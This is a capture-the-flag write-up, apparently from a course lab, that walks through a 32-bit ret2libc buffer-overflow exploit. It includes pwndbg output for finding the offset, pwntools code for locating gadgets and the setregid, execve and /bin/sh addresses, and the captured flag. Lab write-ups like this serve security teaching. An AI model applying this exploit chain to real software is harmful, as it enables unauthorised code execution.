First we find out what is the buffer's size
```
 ► 0x565ac695 <input_func+80>    call   read@plt <read@plt>
        fd: 0x0
        buf: 0xffef957c —▸ 0xffef95b8 ◂— 0x1
        nbytes: 0x88
```
We run `info frame to check ths stack`
```
pwndbg> info frame
Stack level 0, frame at 0xffef95d0:
 eip = 0x565ac695 in input_func; saved eip = 0x565ac6b6
 called by frame at 0xffef95e0
 Arglist at 0xffef95c8, args: 
 Locals at 0xffef95c8, Previous frame's sp is 0xffef95d0
 Saved registers:
  ebx at 0xffef95c4, ebp at 0xffef95c8, eip at 0xffef95cc
```
We now have the buffer length:
```
pwndbg> x/s 0xffef95cc-0xffef957c
0x50: 
```
Next, since the program already provide us the leaked libc printf address, we do not need to manually leak the address anymore, we just use:
`libc_base = leaked_function_address - libc.symbol_function` to get the libc base.

Now once we have the libc base, everything becomes simple. We first use 
`libc.address = libc_base` to assign libc_base to our process. The alternative way to do it is we just add `libc_base` to every operation we want to use.
Right here I am using the alternative way:
```
rop = ROP(libc)
r2 = rop.find_gadget(['pop edi', 'pop ebp', 'ret'])
pop_pop_ret = r2.address + libc_base

setregid_addr = libc_base + libc.symbols['setregid']
execve_addr   = libc_base + libc.symbols['execve']
binsh_addr    = libc_base + next(libc.search(b"/bin/sh\x00"))
```
Important thing to notice here is that, if you use `libc.search`, then what you search for will return exactly address contains the string literal, Ex. search `bin/sh` will return the address for `bin/sh` instead of `/bin/sh`.
After that we can start building our payload, for 32-bit convention we have: 
(func_addr)(pop_addr)(argv)(argv).... if 3 argv, then the pop_addr suppose to have 3 pop operations regardless the register it use if it is 32-bit program.

Finally we use `catflag`
```
$ cat flag
[DEBUG] Sent 0x9 bytes:
    b'cat flag\n'
[DEBUG] Received 0x24 bytes:
    b'cs6332{5y5TEM_In_d4_l18k_WY7h_4Slr}\n'
cs6332{5y5TEM_In_d4_l18k_WY7h_4Slr}
```
